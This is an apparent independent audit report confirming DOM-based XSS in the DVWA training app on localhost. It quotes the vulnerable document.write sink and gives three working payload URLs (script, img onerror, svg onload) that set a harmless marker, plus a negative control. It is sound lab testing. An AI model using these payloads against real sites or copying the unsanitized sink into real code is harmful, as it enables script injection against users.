# H11 Independent Audit — DOM-based XSS (`vulnerabilities/xss_d/`)

**Hypothesis:** A client-side script at `vulnerabilities/xss_d/` writes a URL parameter into the DOM without sanitization, enabling DOM-based XSS.

**Auditor:** independent subagent (did not read verifier evidence `H11.md`).

**Target:** `http://localhost:4280` (DVWA), auth `admin` / `password`, security level **low**.

**Unique success marker:** `AUDIT_H11_9f3c2a71` assigned to `window.__AUDIT_H11` via injected JS.

---

## 1. Source review (read-only clone)

`targets/dvwa/vulnerabilities/xss_d/index.php` embeds this client-side sink (security low includes `source/low.php`, which adds no filtering):

```javascript
if (document.location.href.indexOf("default=") >= 0) {
    var lang = document.location.href.substring(document.location.href.indexOf("default=")+8);
    document.write("<option value='" + lang + "'>" + decodeURI(lang) + "</option>");
    document.write("<option value='' disabled='disabled'>----</option>");
}
```

The full query value after `default=` is concatenated into HTML via `document.write` with no sanitization. That is a classic DOM XSS source→sink chain (`location.href` → `document.write`).

Live page HTML (authenticated GET) confirmed the same inline script is served under low security.

---

## 2. Independent live reproduction (headless Chrome + CDP)

Auth: PHP session cookie + `security=low`. Browser: Google Chrome headless, remote debugging, cookies set via `Network.setCookie`, then `Page.navigate` + `Runtime.evaluate`.

**Success criterion (chosen by auditor, not copied from verifier):** after navigation, `window.__AUDIT_H11 === "AUDIT_H11_9f3c2a71"`.

### Payload A (confirmed)

```
http://localhost:4280/vulnerabilities/xss_d/?default=</select><script>window.__AUDIT_H11='AUDIT_H11_9f3c2a71'</script><select>
```

(Browser normalizes href encoding of `<>`; `decodeURI` on the `lang` substring restores tags for `document.write`.)

**Observed:**

- `window.__AUDIT_H11` → `"AUDIT_H11_9f3c2a71"`
- DOM after write included `</select><script>window.__AUDIT_H11='AUDIT_H11_9f3c2a71'</script><select>` outside the original select, i.e. the script ran.

### Payload B (confirmed, alternate)

```
http://localhost:4280/vulnerabilities/xss_d/?default=x'><img src=x onerror=window.__AUDIT_H11='AUDIT_H11_9f3c2a71'>
```

**Observed:** `window.__AUDIT_H11` → `"AUDIT_H11_9f3c2a71"` (img `onerror` executed after breakout from the option attribute).

### Payload C (confirmed, alternate)

```
http://localhost:4280/vulnerabilities/xss_d/?default=</select><svg/onload=window.__AUDIT_H11='AUDIT_H11_9f3c2a71'>
```

**Observed:** `window.__AUDIT_H11` → `"AUDIT_H11_9f3c2a71"`.

### Negative control

`?default=English` → marker unset; page behaves normally (language option only).

### Note on encoding

Fully percent-encoding the entire payload (including `=` and `<>` as `%3C` / `%3D` / etc.) can leave `decodeURI`-reserved sequences intact and prevent tag breakout. Partial encoding consistent with a normal browser navigation still yields script execution, as shown above.

---

## 3. Verdict

**audited-confirmed**

DOM-based XSS is real at `vulnerabilities/xss_d/` under low security: unsanitized use of the `default` URL parameter in `document.write` executes attacker-controlled JavaScript in the page origin. Reproduced with an independent marker and multiple distinct payloads under a real browser JS engine.
